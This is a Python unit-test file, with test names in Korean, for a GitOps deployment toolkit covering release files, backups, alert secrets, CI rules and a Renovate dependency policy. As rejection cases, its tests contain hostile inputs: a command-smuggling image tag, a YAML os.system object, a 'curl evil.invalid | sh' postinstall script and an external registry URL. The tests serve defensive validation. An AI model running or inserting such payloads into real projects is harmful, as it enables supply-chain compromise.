"""파일 권한·원자적 갱신·배포 요청·백업·알림의 실패 경계를 검증한다."""
import copy
from datetime import datetime, timedelta, timezone
import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import unittest
from unittest.mock import patch
sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import alert_delivery as alert
import ci_compatibility as ci
import gitops_control as control
import gitops_release as release
import notify_indexnow as indexnow
import ops_commands
import renovate_policy as policy
import runtime_images_from_manifest as runtime
import security_update
import update_release_images
from ops_common import documents, git, json_text, locked

SCRIPTS = Path(__file__).resolve().parents[1]
ROOT = SCRIPTS.parents[2]
SHA = 'a' * 40
DIGEST = 'sha256:' + 'b' * 64


class FilesTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)

    def private(self, name, contents):
        path = self.root / name
        path.write_text(contents)
        path.chmod(0o600)
        return path

    def test_release_env를_원자적으로_갱신하고_원본을_보존한다(self):
        path = self.private('release.env', '# 원본\nPUBLIC_HOST=happy-gallery.com\n')
        with patch.dict(os.environ, {'HAPPYGALLERY_GITOPS_PHASE': 'prepare'}):
            update_release_images.update([str(path), SHA, DIGEST, DIGEST])
        self.assertIn('APP_IMAGE=ghcr.io/ljkhyeong/happygallery-app:', path.read_text())
        self.assertEqual('# 원본\nPUBLIC_HOST=happy-gallery.com\n', Path(str(path) + '.previous').read_text())
        self.assertEqual(0o600, path.stat().st_mode & 0o777)

    def test_release_env의_형식_권한_경합_오류는_원본을_보존한다(self):
        for content in ('X=1\nX=2\n', 'export X=1\n', 'X=1\r\n'):
            path = self.private('release.env', content)
            with self.assertRaises(ValueError):
                update_release_images.update(['--check', str(path)])
            self.assertEqual(content, path.read_bytes().decode())
        path = self.private('release.env', 'X=1\n')
        path.chmod(0o644)
        with self.assertRaises(ValueError):
            update_release_images.update(['--check', str(path)])
        path.chmod(0o600)
        with locked(str(path) + '.lock'), self.assertRaises(BlockingIOError):
            update_release_images.update(['--check', str(path)])
        self.assertEqual('X=1\n', path.read_text())

    def test_runtime_inventory는_누락_중복_latest_불일치를_거절한다(self):
        import yaml
        docs = [{'kind': kind, 'metadata': {'name': name}, 'spec': {'template': {'spec': {'containers': [{'name': container, 'image': name + ':1.0.0'}]}}}} for kind, name, container in runtime.TARGETS.values()]
        manifest = self.root / 'manifest.yaml'
        manifest.write_text(yaml.safe_dump_all(docs))
        refs = runtime.references(manifest)
        metadata = self.private('runtime.env', ''.join(f'{key}_IMAGE={image}\n{key}_IMAGE_DIGEST={DIGEST}\n' for key, image in refs))
        self.assertEqual(5, len(runtime.inventory(manifest, metadata)))
        metadata.write_text(metadata.read_text() + 'UNKNOWN_IMAGE=x\n')
        with self.assertRaises(ValueError):
            runtime.inventory(manifest, metadata)
        for modified in [docs[:-1], docs + [docs[0]]]:
            manifest.write_text(yaml.safe_dump_all(modified))
            with self.assertRaises(ValueError):
                runtime.references(manifest)
        for image in ('mysql:latest', 'mysql', 'mysql@sha256:no', 'mysql:1;touch /tmp/x'):
            modified = copy.deepcopy(docs)
            modified[0]['spec']['template']['spec']['containers'][0]['image'] = image
            manifest.write_text(yaml.safe_dump_all(modified))
            with self.assertRaises(ValueError):
                runtime.references(manifest)

    def test_YAML_별칭과_중복키와_객체생성을_거절한다(self):
        for content in ('x: 1\nx: 2', 'x: &a [1]\ny: *a', '!!python/object/apply:os.system ["false"]'):
            path = self.root / 'bad.yaml'
            path.write_text(content)
            with self.assertRaises(Exception):
                documents(path)

    def test_백업_정리는_최근_복구본이_없으면_중단한다(self):
        now = datetime.now(timezone.utc)
        old = (now - timedelta(days=40)).strftime('%Y%m%dT%H%M%SZ')
        latest = now.strftime('%Y%m%dT%H%M%SZ')
        remote = self.root / 'remote-files'
        remote.write_text(f'happygallery-{old}.recovery.env\nhappygallery-{old}.sql.gz.age\n')
        with self.assertRaises(ValueError):
            ops_commands.command('backup-expired', ['30', str(self.root)])
        remote.write_text(remote.read_text() + f'happygallery-{latest}.recovery.env\nreleases/keep.tar\n')
        ops_commands.command('backup-expired', ['30', str(self.root)])
        self.assertIn(old, (self.root / 'expired-markers').read_text())
        self.assertNotIn('releases/', (self.root / 'expired-payloads').read_text())
        for value in ('0', '6', 'x', '-1'):
            with self.assertRaises(ValueError):
                ops_commands.command('backup-expired', [value, str(self.root)])

    def test_최신_복구본을_파일에서_읽고_생성시각을_검사한다(self):
        from contextlib import redirect_stdout
        from io import StringIO
        now = datetime.now(timezone.utc)
        listing = self.root / 'listing'
        latest = 'happygallery-' + now.strftime('%Y%m%dT%H%M%SZ') + '.recovery.env'
        listing.write_text('unrelated\n' + latest + '\n')
        output = StringIO()
        with redirect_stdout(output):
            ops_commands.command('backup-latest', [str(listing)])
        self.assertEqual(latest, output.getvalue().strip())
        for age in (timedelta(days=3), timedelta(minutes=-10)):
            listing.write_text('happygallery-' + (now - age).strftime('%Y%m%dT%H%M%SZ') + '.recovery.env\n')
            with self.assertRaisesRegex(ValueError, '48시간'):
                ops_commands.command('backup-latest', [str(listing)])

    def test_백업_캐시_정리는_링크를_따라가지_않는다(self):
        outside = self.root / 'outside'
        outside.mkdir()
        (outside / 'keep').write_text('보존')
        (self.root / '20200101T000000Z').symlink_to(outside, target_is_directory=True)
        for name in ('20260101T000000Z', '20260102T000000Z', '20260103T000000Z'):
            (self.root / name).mkdir()
        ops_commands.command('backup-prune-cache', [str(self.root), '20260103T000000Z'])
        self.assertTrue((outside / 'keep').is_file())
        self.assertFalse((self.root / '20260101T000000Z').exists())
        self.assertTrue((self.root / '20260102T000000Z').is_dir())

    def test_알림_입력_권한과_명령문_키중복을_검사한다(self):
        for text in ('export SECRET=x\n', 'X=one\nX=two\n', 'x=lower\n'):
            with self.assertRaises(alert.ConfigError):
                alert.parse_env(text)
        self.assertEqual({'X': '$(not-executed)'}, alert.parse_env('X=$(not-executed)\n'))
        path = self.private('alert.env', 'ALERT_PROVIDER=telegram\nTELEGRAM_BOT_TOKEN=123:secret\nTELEGRAM_CHAT_ID=-100\n')
        self.assertEqual(-100, alert.telegram_settings(alert.alert_settings(path))['chat_id'])
        path.chmod(0o644)
        with self.assertRaises(alert.ConfigError):
            alert.private_contents(path)

    def test_Telegram_Secret에만_토큰을_기록한다(self):
        path = self.private('telegram.env', 'ALERT_PROVIDER=telegram\nTELEGRAM_BOT_TOKEN=123:secret\nTELEGRAM_CHAT_ID=-100\n')
        output = self.root / 'output'
        output.mkdir(mode=0o700)
        alert.render('unused', path, output)
        config = (output / 'alertmanager.yml').read_text()
        self.assertNotIn('123:secret', config)
        self.assertEqual('123:secret', (output / 'telegram-bot-token').read_text())
        self.assertIn('telegram-bot-token', config)
        self.assertEqual(0o600, (output / 'telegram-bot-token').stat().st_mode & 0o777)
        with self.assertRaises(alert.ConfigError):
            alert.render('unused', path, output)

    def test_SMTP_STARTTLS를_강제하고_자격증명은_설정에서_분리한다(self):
        app = self.private('app.env', 'EMAIL_VERIFICATION_SMTP_HOST=smtp.example.org\nEMAIL_VERIFICATION_SMTP_USERNAME=api\nEMAIL_VERIFICATION_SMTP_PASSWORD=special-$;pass\nEMAIL_VERIFICATION_FROM=sender@example.org\n')
        alerts = self.private('alert.env', 'ALERT_EMAIL_TO=receiver@example.org\n')
        output = self.root / 'smtp'
        output.mkdir(mode=0o700)
        alert.render(app, alerts, output)
        self.assertNotIn('special-$;pass', (output / 'alertmanager.yml').read_text())
        self.assertEqual('special-$;pass', (output / 'smtp-password').read_text())
        for suffix in ('EMAIL_VERIFICATION_STARTTLS_ENABLED=false\n', 'EMAIL_VERIFICATION_SSL_ENABLED=true\n', 'EMAIL_VERIFICATION_SMTP_PORT=465\n'):
            modified = self.private('bad.env', app.read_text() + suffix)
            with self.assertRaises(alert.ConfigError):
                alert.smtp_settings(modified, alerts)

    def test_웹훅_주소_오류에_비밀값을_출력하지_않는다(self):
        for url in ('https://user:secret@host.org/path', 'https://example.com/path', 'https://host.org/path#secret', 'https://host.org/path\nsecret'):
            path = self.private('webhook', url)
            output = self.root / 'webhook-output'
            output.mkdir(mode=0o700, exist_ok=True)
            with self.assertRaises(alert.ConfigError):
                alert.render('unused', path, output)


class GitopsTest(unittest.TestCase):
    def setUp(self):
        self.release = {'source_sha': SHA, 'app_digest': DIGEST, 'frontend_digest': DIGEST, 'acme_email': 'ops@example.org', 'manifest_sha256': 'c' * 64}

    def test_정확한_요청_필드만_허용한다(self):
        self.assertEqual(('schedule', None), control.request('{"phase":"schedule"}'))
        with self.assertRaises(ValueError):
            control.request('{"phase":"schedule","daily_backup_time":"02:30"}')
        self.assertEqual(('prepare', self.release), control.request(json_text({**self.release, 'phase': 'prepare'})))
        for change in ({'phase': 'shell'}, {'source_sha': 'main'}, {'app_digest': 'latest'}, {'manifest_sha256': 'x'}, {'extra': 'command'}):
            with self.subTest(change=change), self.assertRaises(ValueError):
                control.request(json_text({**self.release, 'phase': 'prepare', **change}))

    def test_완료요청이_준비기록과_다르면_실행하지_않는다(self):
        with tempfile.TemporaryDirectory() as directory, patch.dict(os.environ, {'HOME': directory}), patch.object(control, 'execute') as execute:
            with self.assertRaisesRegex(ValueError, '준비한 요청'):
                control.handle('complete', self.release)
            execute.assert_not_called()

    def test_hook은_API토큰없이_고정_digest와_socket만_사용한다(self):
        for phase, hook_name in [('prepare', 'PreSync'), ('complete', 'PostSync'), ('failed', 'SyncFail')]:
            hook = release.hook(phase, self.release)
            pod = hook['spec']['template']['spec']
            self.assertFalse(pod['automountServiceAccountToken'])
            self.assertEqual(hook_name, hook['metadata']['annotations']['argocd.argoproj.io/hook'])
            self.assertIn('@' + DIGEST, pod['containers'][0]['image'])
            self.assertEqual('Directory', pod['volumes'][0]['hostPath']['type'])
            self.assertEqual(self.release, {key: value for key, value in json.loads(pod['containers'][0]['env'][0]['value']).items() if key != 'phase'})
            self.assertEqual(0, hook['spec']['backoffLimit'])

    def test_manifest_해시는_키와_문서_순서에_의존하지_않는다(self):
        import yaml
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / 'manifest'
            docs = [{'apiVersion': 'v1', 'kind': 'Service', 'metadata': {'name': 'a'}}, {'kind': 'ConfigMap', 'metadata': {'name': 'b'}, 'apiVersion': 'v1'}]
            path.write_text(yaml.safe_dump_all(docs, sort_keys=False))
            before = release.manifest_digest(path)
            path.write_text(yaml.safe_dump_all(docs[::-1], sort_keys=True))
            self.assertEqual(before, release.manifest_digest(path))
            docs[0]['metadata']['name'] = 'changed'
            path.write_text(yaml.safe_dump_all(docs))
            self.assertNotEqual(before, release.manifest_digest(path))

    def test_CI는_PR기준과_GitOps승격기준을_구분한다(self):
        other = 'b' * 40
        self.assertEqual(SHA, ci.baseline({'pull_request': {'base': {'sha': SHA}}}, other))
        for event in ({}, {'before': other}, {'schedule': 'daily'}):
            self.assertEqual(SHA, ci.baseline(event, SHA))
            for missing in ('invalid', None):
                with self.assertRaises(ValueError):
                    ci.baseline(event, missing)

    def test_최초_설치_기준은_브랜치가_없을_때만_허용한다(self):
        with patch.dict(os.environ, INITIAL_RELEASE_SHA=SHA), patch.object(ci, 'run') as probe:
            probe.return_value.returncode = 1
            self.assertEqual(SHA, ci.published_sha())
            probe.return_value.returncode = 0
            with patch.object(ci, 'git', return_value='{}'), self.assertRaises(KeyError):
                ci.published_sha()

    def test_Gradle_변경은_그룹_제한_없이_두_모듈을_검사한다(self):
        for path in ('build.gradle', 'bootstrap/build.gradle', 'gradle/libs.versions.toml'):
            check, = ci.backend_checks(['README.md', path])
            self.assertCountEqual(check['task'].split(), [':application:check', ':adapter-in-web:check'])
        self.assertCountEqual([job['task'] for job in ci.backend_checks(['Example.java'])], [
            ':application:check -PciTestGroup=core', ':application:check -PciTestGroup=commerce',
            ':adapter-in-web:check'])

    def test_예약만_바꾸면_앱을_빌드하지_않지만_누적된_앱_변경은_배포한다(self):
        settings = 'deploy/k3s/host-settings.yml'
        self.assertTrue(ci.skip_app_build([settings]))
        self.assertTrue(ci.skip_app_build([settings, 'README.md']))
        self.assertFalse(ci.skip_app_build([settings, 'app.java']))
        self.assertFalse(ci.skip_app_build([settings, 'deploy/k3s/base/app.yaml']))

    def test_문서_생략은_명시적_목록에만_적용한다(self):
        docs = ['HANDOFF.md', 'docs/ADR/test.md', 'deploy/k3s/worker.md',
                '.agents/skills/api-contract/SKILL.md', '.agents/skills/api-contract/references/example.md',
                '.agents/skills/api-contract/agents/openai.yaml']
        self.assertTrue(ci.docs_only(docs))
        self.assertFalse(ci.docs_only([]))
        for path in ('docs/PRD/openapi3.json', 'app.java', 'frontend/a.md', 'deploy/k3s/app.yaml',
                     'deploy/k3s/scripts/ci_compatibility.py', '.agents/skills/api-contract/scripts/check.py',
                     '.agents/skills/api-contract/config.yaml', '.github/workflows/production.yml'):
            with self.subTest(path=path):
                self.assertFalse(ci.docs_only([*docs, path]))


class RenovatePolicyTest(unittest.TestCase):
    def test_동일계열_정식_패치만_허용한다(self):
        for old, new in [('4.1.0', '4.1.1'), ('^8.5.2', '^8.5.3'), ('1.2.3.Final', '1.2.4.Final')]:
            policy.patch(old, new)
        for old, new in [('0.1.1', '0.1.2'), ('4.1.0', '4.2.0'), ('4.1.0', '5.0.0'), ('4.1.0', '4.1.0'), ('4.1.0', '4.0.9'), ('^1.2.3', '~1.2.4'), ('1.2.3', 'https://evil.invalid')]:
            with self.subTest(old=old, new=new), self.assertRaises(ValueError):
                policy.patch(old, new)

    def test_Gradle의_실행코드_변경은_버전변경과_구분한다(self):
        policy.gradle("id 'boot' version '4.1.0'", "id 'boot' version '4.1.1'")
        with self.assertRaises(ValueError):
            policy.gradle("version '4.1.0'", "version '4.1.1'; exec('evil')")

    def test_npm_스크립트_추가와_소스교체를_거절한다(self):
        old = {'dependencies': {'router': '^8.5.2'}, 'scripts': {'build': 'vite build'}}
        fresh = copy.deepcopy(old)
        fresh['dependencies']['router'] = '^8.5.3'
        policy.package(json.dumps(old), json.dumps(fresh))
        fresh['scripts']['postinstall'] = 'curl evil.invalid | sh'
        with self.assertRaises(ValueError):
            policy.package(json.dumps(old), json.dumps(fresh))

    def test_잠금파일의_간접_마이너업데이트와_외부_registry를_거절한다(self):
        old = {'lockfileVersion': 3, 'packages': {'node_modules/x': {'version': '1.2.3', 'resolved': 'https://registry.npmjs.org/x/-/x-1.2.3.tgz', 'integrity': 'sha512-YQ=='}}}
        fresh = copy.deepcopy(old)
        fresh['packages']['node_modules/x'].update(version='1.2.4', resolved='https://registry.npmjs.org/x/-/x-1.2.4.tgz', integrity='sha512-Yg==')
        policy.lockfile(json.dumps(old), json.dumps(fresh))
        for key, value in [('version', '1.3.0'), ('resolved', 'https://evil.invalid/x.tgz'), ('hasInstallScript', True)]:
            modified = copy.deepcopy(fresh)
            modified['packages']['node_modules/x'][key] = value
            with self.assertRaises(ValueError):
                policy.lockfile(json.dumps(old), json.dumps(modified))

    def test_일반_PR은_자동병합_검사를_적용하지_않는다(self):
        self.assertIn('일반 PR', policy.check('.', {}))

    def test_위장한_security_브랜치를_거절한다(self):
        event = {'pull_request': {'user': {'login': 'someone'}, 'head': {'ref': policy.PREFIX + 'x'}, 'base': {}}}
        with self.assertRaises(ValueError):
            policy.check('.', event)

    def test_보안_수정계획은_동일계열_최소_수정판만_제안한다(self):
        source = "ext['tomcat.version'] = '11.0.1'\n"
        finding = {'Results': [{'Vulnerabilities': [{'Severity': 'HIGH', 'PkgName': 'org.apache.tomcat.embed:tomcat-embed-core', 'InstalledVersion': '11.0.1', 'FixedVersion': '11.0.5, 11.1.0', 'VulnerabilityID': 'CVE-test'}]}]}
        updated, changes, blocked = security_update.plan(source, [finding])
        self.assertEqual({'tomcat.version': '11.0.5'}, changes)
        self.assertIn('11.0.5', updated)
        self.assertFalse(blocked)
        finding['Results'][0]['Vulnerabilities'][0]['FixedVersion'] = '12.0.0'
        self.assertFalse(security_update.plan(source, [finding])[1])
